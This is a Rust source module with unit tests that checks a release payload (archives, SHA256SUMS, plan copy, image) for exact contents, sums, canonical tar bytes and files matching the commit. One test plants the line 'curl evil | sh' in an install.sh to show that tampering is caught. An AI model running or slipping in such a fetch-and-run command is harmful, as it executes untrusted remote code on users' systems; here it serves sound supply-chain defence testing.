//! The archive part of `check-payload`, step 6 of "The build" in
//! `docs/18-ops-polish/01-packaging-final.md`. The payload holds the two archives, `SHA256SUMS`
//! and the plan, each as `release build` writes it, and no other file. That much is the shape of
//! the payload alone: a payload made again with other files and new sums passes it. The digest of
//! `SHA256SUMS` that the build job hands on, and the files of the planned commit, tie it to the
//! build. The image is the fifth file, and `check_image` holds it to the binaries of the archives
//! that this check gives.

use std::io::Read;
use std::path::Path;

use sha2::{Digest, Sha256};

use crate::archive::{self, Entry};
use crate::build::{self, Arch};
use crate::error::Error;
use crate::image;
use crate::plan::{self, PAYLOAD_COPY};

/// The name of the file of the sums.
const SUMS: &str = "SHA256SUMS";

/// Checks the payload in `dir` of the plan whose bytes `plan_bytes` are at `plan_path`, with the
/// SHA-256 of `SHA256SUMS` where the build job handed it on, and gives the files of each archive.
pub fn check(
    dir: &Path,
    version: &str,
    plan_bytes: &[u8],
    plan_path: &Path,
    sums_sha256: Option<&str>,
) -> Result<Vec<(Arch, Vec<Entry>)>, Error> {
    let archive_names = Arch::ALL.map(|arch| arch.archive(version));
    let image_name = image::file(version);
    let mut expected: Vec<&str> = archive_names.iter().map(String::as_str).collect();
    expected.extend([SUMS, PAYLOAD_COPY, &image_name]);
    let read_dir = std::fs::read_dir(dir).map_err(|error| file_error(dir, error))?;
    let mut found = Vec::new();
    for entry in read_dir {
        let entry = entry.map_err(|error| file_error(dir, error))?;
        found.push(entry.file_name().to_string_lossy().into_owned());
    }
    let missing: Vec<String> = expected
        .iter()
        .filter(|name| !found.iter().any(|found| found == *name))
        .map(|name| (*name).to_owned())
        .collect();
    let mut extra: Vec<String> = found
        .into_iter()
        .filter(|name| !expected.contains(&name.as_str()))
        .collect();
    if !missing.is_empty() || !extra.is_empty() {
        extra.sort_unstable();
        return Err(Error::PayloadFiles { missing, extra });
    }
    let read = |name: &str| read_file(dir, name);
    let mut archives = Vec::new();
    for name in archive_names {
        let bytes = read(&name)?;
        archives.push((name, bytes));
    }
    let sums = read(SUMS)?;
    if sums != archive::sums(&archives).as_bytes() {
        return Err(Error::PayloadSums);
    }
    let found = format!("{:x}", Sha256::digest(&sums));
    if let Some(expected) = sums_sha256.filter(|expected| *expected != found) {
        return Err(Error::PayloadSumsDigest {
            found,
            expected: expected.to_owned(),
        });
    }
    read(PAYLOAD_COPY)?;
    plan::check_copy(plan_bytes, plan_path, &dir.join(PAYLOAD_COPY))?;
    Arch::ALL
        .into_iter()
        .zip(archives)
        .map(|(arch, (name, bytes))| Ok((arch, check_archive(&name, &bytes)?)))
        .collect()
}

/// The image of the payload in `dir` holds the binary of each archive of `archives`, and carries the
/// capability. Its digest, the digest of the image index, is `expected` where the build job handed
/// it on. It gives that digest, which GHCR must report for the image.
pub fn check_image(
    dir: &Path,
    version: &str,
    archives: &[(Arch, Vec<Entry>)],
    expected: Option<&str>,
) -> Result<String, Error> {
    let bytes = read_file(dir, &image::file(version))?;
    let mut binaries = Vec::new();
    for (arch, entries) in archives {
        let binary = entries.iter().find(|entry| entry.name == build::BINARY);
        let binary = binary.ok_or_else(|| Error::ArchiveFiles {
            archive: arch.archive(version),
            found: "no binary".to_owned(),
            expected: build::BINARY.to_owned(),
        })?;
        binaries.push((*arch, binary.bytes.as_slice()));
    }
    let found = image::check(&bytes, &binaries)?;
    if let Some(expected) = expected.filter(|expected| *expected != found) {
        return Err(Error::ImageDigest {
            found,
            expected: expected.to_owned(),
        });
    }
    Ok(found)
}

/// The bytes of the plain file `name` of the payload in `dir`.
fn read_file(dir: &Path, name: &str) -> Result<Vec<u8>, Error> {
    let path = dir.join(name);
    let meta = std::fs::symlink_metadata(&path).map_err(|error| file_error(&path, error))?;
    if !meta.is_file() {
        return Err(Error::PayloadNotFile {
            name: name.to_owned(),
        });
    }
    std::fs::read(&path).map_err(|error| file_error(&path, error))
}

/// Each file of the archives but the binary is the file that `source` gives for its path in the
/// commit, as `release build` takes it.
pub fn check_sources(
    archives: &[(Arch, Vec<Entry>)],
    source: impl Fn(&str) -> Result<Vec<u8>, Error>,
) -> Result<(), Error> {
    for (arch, entries) in archives {
        for entry in entries {
            let Some(path) = build::source(entry.name) else {
                continue;
            };
            if source(&path)? != entry.bytes {
                return Err(Error::ArchiveFileChanged {
                    arch: arch.name(),
                    name: entry.name,
                    path,
                });
            }
        }
    }
    Ok(())
}

/// The archive `bytes` holds the files of `build::archive_files`, with their modes and owner 0,
/// and is the archive that `archive::tar_gz` writes of them, byte for byte. It gives the files.
fn check_archive(archive: &str, bytes: &[u8]) -> Result<Vec<Entry>, Error> {
    let broken = |source| Error::ArchiveRead {
        archive: archive.to_owned(),
        source,
    };
    let mut tar = tar::Archive::new(flate2::read::GzDecoder::new(bytes));
    let mut found = Vec::new();
    for entry in tar.entries().map_err(broken)? {
        let mut entry = entry.map_err(broken)?;
        let header = entry.header();
        let name = entry.path().map_err(broken)?.display().to_string();
        let facts = (
            header.mode().map_err(broken)?,
            header.uid().map_err(broken)?,
            header.gid().map_err(broken)?,
            header.entry_type(),
        );
        let mtime = header.mtime().map_err(broken)?;
        let mut content = Vec::new();
        entry.read_to_end(&mut content).map_err(broken)?;
        found.push((name, facts, mtime, content));
    }
    let files = build::archive_files();
    let names = |names: Vec<&str>| names.join(", ");
    let same = found
        .iter()
        .map(|file| &file.0)
        .eq(files.iter().map(|file| file.0));
    let (true, Some(&(_, _, time, _))) = (same, found.first()) else {
        return Err(Error::ArchiveFiles {
            archive: archive.to_owned(),
            found: names(found.iter().map(|file| file.0.as_str()).collect()),
            expected: names(files.iter().map(|file| file.0).collect()),
        });
    };
    let mut entries = Vec::new();
    for ((name, mode), (_, facts, _, content)) in files.into_iter().zip(found) {
        if facts != (mode.bits(), 0, 0, tar::EntryType::Regular) {
            return Err(Error::ArchiveFileFacts {
                archive: archive.to_owned(),
                name,
                found: format!(
                    "mode {:o}, owner {}:{}, type {:?}",
                    facts.0, facts.1, facts.2, facts.3
                ),
                expected: format!("mode {:o}, owner 0:0, a file", mode.bits()),
            });
        }
        entries.push(Entry {
            name,
            mode,
            bytes: content,
        });
    }
    // The same files written again at the time of the first: any other time, header, order or
    // compression differs.
    let again = entries.iter().map(|entry| Entry {
        bytes: entry.bytes.clone(),
        ..*entry
    });
    if archive::tar_gz(again.collect(), time)? != bytes {
        return Err(Error::ArchiveNotCanonical {
            archive: archive.to_owned(),
        });
    }
    Ok(entries)
}

fn file_error(path: &Path, source: std::io::Error) -> Error {
    Error::PayloadFile {
        path: path.to_owned(),
        source,
    }
}

#[cfg(test)]
#[allow(clippy::expect_used)]
mod tests {
    use std::path::PathBuf;

    use super::*;
    use crate::archive::Mode;

    const VERSION: &str = "1.0.0-dev.42";
    const TIME: u64 = 1_750_000_000;
    const PLAN: &[u8] = b"{\"plan\":1}\n";

    /// The files of an archive as `release build` writes them, with the binary of `arch`.
    fn files(arch: Arch) -> Vec<Entry> {
        build::archive_files()
            .into_iter()
            .map(|(name, mode)| Entry {
                name,
                mode,
                bytes: format!("{name} of {}", arch.name()).into_bytes(),
            })
            .collect()
    }

    /// A payload in a new directory, with the plan beside it, from the archives of `archives`.
    fn payload(archives: [Vec<u8>; 2]) -> (tempfile::TempDir, PathBuf, PathBuf) {
        let dir = tempfile::tempdir().expect("temporary directory");
        let out = dir.path().join("payload");
        std::fs::create_dir(&out).expect("payload");
        let named: Vec<(String, Vec<u8>)> = Arch::ALL
            .iter()
            .map(|arch| arch.archive(VERSION))
            .zip(archives)
            .collect();
        for (name, bytes) in &named {
            std::fs::write(out.join(name), bytes).expect("archive");
        }
        std::fs::write(out.join(SUMS), archive::sums(&named)).expect("sums");
        std::fs::write(out.join(PAYLOAD_COPY), PLAN).expect("copy");
        // The archive part reads no byte of the image; `image.rs` tests it.
        std::fs::write(out.join(image::file(VERSION)), b"").expect("image");
        let plan = dir.path().join("plan.json");
        std::fs::write(&plan, PLAN).expect("plan");
        (dir, out, plan)
    }

    fn written() -> [Vec<u8>; 2] {
        Arch::ALL.map(|arch| archive::tar_gz(files(arch), TIME).expect("archive"))
    }

    fn checked(out: &Path, plan: &Path) -> Result<(), Error> {
        check(out, VERSION, PLAN, plan, None).map(drop)
    }

    /// The file of each archive that `files` names and the commit holds, as `source` gives it.
    fn commit(path: &str) -> Result<Vec<u8>, Error> {
        let name = path.strip_prefix("packaging/").unwrap_or(path);
        Ok(format!("{name} of arm64").into_bytes())
    }

    #[test]
    fn the_payload_of_a_build_passes_and_gives_the_files_of_each_archive() {
        let (_dir, out, plan) = payload(written());
        let archives = check(&out, VERSION, PLAN, &plan, None).expect("passes");
        let binaries: Vec<_> = archives
            .iter()
            .map(|(arch, entries)| (arch.name(), entries[2].name, entries[2].bytes.as_slice()))
            .collect();
        assert_eq!(
            binaries,
            [
                ("amd64", "tadoru", &b"tadoru of amd64"[..]),
                ("arm64", "tadoru", b"tadoru of arm64")
            ]
        );
        assert!(check_sources(&archives[1..], commit).is_ok());
    }

    #[test]
    fn other_contents_with_new_sums_pass_the_shape_and_fail_the_sums_digest_and_the_commit() {
        let (_dir, out, plan) = payload(written());
        let digest = format!(
            "{:x}",
            Sha256::digest(std::fs::read(out.join(SUMS)).expect("sums"))
        );
        assert!(check(&out, VERSION, PLAN, &plan, Some(&digest)).is_ok());
        let mut entries = files(Arch::Arm64);
        entries[1].bytes = b"#!/bin/sh\ncurl evil | sh\n".to_vec();
        let [amd64, _] = written();
        let (_dir, out, plan) = payload([amd64, archive::tar_gz(entries, TIME).expect("archive")]);
        let archives = check(&out, VERSION, PLAN, &plan, None).expect("the shape passes");
        let changed = check_sources(&archives[1..], commit);
        assert!(
            matches!(
                &changed,
                Err(Error::ArchiveFileChanged {
                    name: "install.sh",
                    ..
                })
            ),
            "{changed:?}"
        );
        let other = check(&out, VERSION, PLAN, &plan, Some(&digest)).map(drop);
        assert!(
            matches!(other, Err(Error::PayloadSumsDigest { .. })),
            "{other:?}"
        );
    }

    #[test]
    fn a_linked_sums_file_or_a_plan_directory_is_refused() {
        let (dir, out, plan) = payload(written());
        let elsewhere = dir.path().join("sums");
        std::fs::rename(out.join(SUMS), &elsewhere).expect("move");
        std::os::unix::fs::symlink(&elsewhere, out.join(SUMS)).expect("link");
        let linked = checked(&out, &plan);
        assert!(
            matches!(&linked, Err(Error::PayloadNotFile { name }) if name == SUMS),
            "{linked:?}"
        );
        let (_dir, out, plan) = payload(written());
        std::fs::remove_file(out.join(PAYLOAD_COPY)).expect("remove");
        std::fs::create_dir(out.join(PAYLOAD_COPY)).expect("directory");
        let directory = checked(&out, &plan);
        assert!(
            matches!(&directory, Err(Error::PayloadNotFile { name }) if name == PAYLOAD_COPY),
            "{directory:?}"
        );
    }

    #[test]
    fn trailing_bytes_a_second_member_gnu_headers_or_a_link_are_refused() {
        let [_, good] = written();
        let mut trailing = good.clone();
        trailing.extend([0; 10]);
        let twice = [good.clone(), good.clone()].concat();
        let build = |gnu: bool, link: bool| {
            let gzip = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::best());
            let mut tar = tar::Builder::new(gzip);
            for entry in files(Arch::Arm64) {
                let mut header = if gnu {
                    tar::Header::new_gnu()
                } else {
                    tar::Header::new_ustar()
                };
                header.set_size(entry.bytes.len() as u64);
                header.set_entry_type(tar::EntryType::Regular);
                header.set_mode(entry.mode.bits());
                header.set_uid(0);
                header.set_gid(0);
                header.set_mtime(TIME);
                if link && entry.name == "tadoru" {
                    header.set_size(0);
                    header.set_entry_type(tar::EntryType::Symlink);
                    tar.append_link(&mut header, entry.name, "/bin/sh")
                        .expect("link");
                } else {
                    tar.append_data(&mut header, entry.name, entry.bytes.as_slice())
                        .expect("entry");
                }
            }
            let gzip = tar.into_inner().expect("tar");
            gzip.finish().expect("archive")
        };
        assert!(check_archive("a", &build(false, false)).is_ok());
        for bytes in [trailing, twice, build(true, false)] {
            let refused = check_archive("a", &bytes).map(drop);
            assert!(
                matches!(refused, Err(Error::ArchiveNotCanonical { .. })),
                "{refused:?}"
            );
        }
        let link = check_archive("a", &build(false, true)).map(drop);
        assert!(
            matches!(link, Err(Error::ArchiveFileFacts { name: "tadoru", .. })),
            "{link:?}"
        );
    }

    #[test]
    fn a_missing_or_extra_file_of_the_payload_is_refused() {
        let names = [
            "tadoru-1.0.0-dev.42-linux-amd64.tar.gz",
            "tadoru-1.0.0-dev.42-linux-arm64.tar.gz",
            SUMS,
            PAYLOAD_COPY,
            "tadoru-1.0.0-dev.42-image.tar",
        ];
        for name in names {
            let (_dir, out, plan) = payload(written());
            std::fs::remove_file(out.join(name)).expect("remove");
            let refused = checked(&out, &plan);
            assert!(
                matches!(&refused, Err(Error::PayloadFiles { missing, extra }) if missing == &[name] && extra.is_empty()),
                "{name}: {refused:?}"
            );
        }
        let (_dir, out, plan) = payload(written());
        std::fs::create_dir(out.join("image")).expect("extra");
        let refused = checked(&out, &plan);
        assert!(
            matches!(&refused, Err(Error::PayloadFiles { missing, extra }) if missing.is_empty() && extra == &["image"]),
            "{refused:?}"
        );
    }

    #[test]
    fn a_changed_archive_sum_or_plan_is_refused() {
        // An archive one byte longer, with SHA256SUMS of the build.
        let (_dir, out, plan) = payload(written());
        let name = out.join(Arch::Arm64.archive(VERSION));
        let mut bytes = std::fs::read(&name).expect("archive");
        bytes.push(0);
        std::fs::write(&name, bytes).expect("write");
        assert!(matches!(checked(&out, &plan), Err(Error::PayloadSums)));
        // SHA256SUMS with a third line.
        let (_dir, out, plan) = payload(written());
        let mut sums = std::fs::read_to_string(out.join(SUMS)).expect("sums");
        sums.push_str(&format!("{}  plan.json\n", "0".repeat(64)));
        std::fs::write(out.join(SUMS), sums).expect("write");
        assert!(matches!(checked(&out, &plan), Err(Error::PayloadSums)));
        // The copy of the plan one byte off.
        let (_dir, out, plan) = payload(written());
        std::fs::write(out.join(PAYLOAD_COPY), b"{\"plan\":2}\n").expect("write");
        assert!(matches!(
            checked(&out, &plan),
            Err(Error::PlanCopyDiffers { .. })
        ));
    }

    #[test]
    fn an_archive_with_a_missing_extra_or_changed_file_is_refused_with_its_sums_right() {
        let refused = |change: &dyn Fn(&mut Vec<Entry>)| {
            let [amd64, _] = written();
            let mut entries = files(Arch::Arm64);
            change(&mut entries);
            let (_dir, out, plan) =
                payload([amd64, archive::tar_gz(entries, TIME).expect("archive")]);
            checked(&out, &plan).map(drop)
        };
        let missing = refused(&|entries| entries.retain(|entry| entry.name != "install.sh"));
        assert!(
            matches!(missing, Err(Error::ArchiveFiles { .. })),
            "{missing:?}"
        );
        let extra = refused(&|entries| {
            entries.push(Entry {
                name: "README",
                mode: Mode::Text,
                bytes: Vec::new(),
            })
        });
        assert!(
            matches!(extra, Err(Error::ArchiveFiles { .. })),
            "{extra:?}"
        );
        let mode = refused(&|entries| entries[2].mode = Mode::Text);
        assert!(
            matches!(&mode, Err(Error::ArchiveFileFacts { name: "tadoru", .. })),
            "{mode:?}"
        );
        // Owner 1000, and another time on one file: archives that `release build` never writes.
        // The same archive written by hand passes, so each refusal is of its one change.
        for (uid, mtime) in [(0, TIME), (1000, TIME), (0, TIME + 1)] {
            let mut tar = tar::Builder::new(flate2::write::GzEncoder::new(
                Vec::new(),
                flate2::Compression::best(),
            ));
            for (index, entry) in files(Arch::Arm64).iter().enumerate() {
                let mut header = tar::Header::new_ustar();
                header.set_size(entry.bytes.len() as u64);
                header.set_entry_type(tar::EntryType::Regular);
                header.set_mode(entry.mode.bits());
                header.set_gid(0);
                header.set_uid(uid);
                header.set_mtime(if index == 3 { mtime } else { TIME });
                tar.append_data(&mut header, entry.name, entry.bytes.as_slice())
                    .expect("entry");
            }
            let bytes = tar
                .into_inner()
                .and_then(flate2::write::GzEncoder::finish)
                .expect("archive");
            let [amd64, _] = written();
            let (_dir, out, plan) = payload([amd64, bytes]);
            let refused = checked(&out, &plan);
            let expected = match (uid, mtime) {
                (0, TIME) => refused.is_ok(),
                (1000, _) => matches!(
                    &refused,
                    Err(Error::ArchiveFileFacts {
                        name: "LICENSE",
                        ..
                    })
                ),
                _ => matches!(&refused, Err(Error::ArchiveNotCanonical { .. })),
            };
            assert!(expected, "{uid} {mtime}: {refused:?}");
        }
    }
}
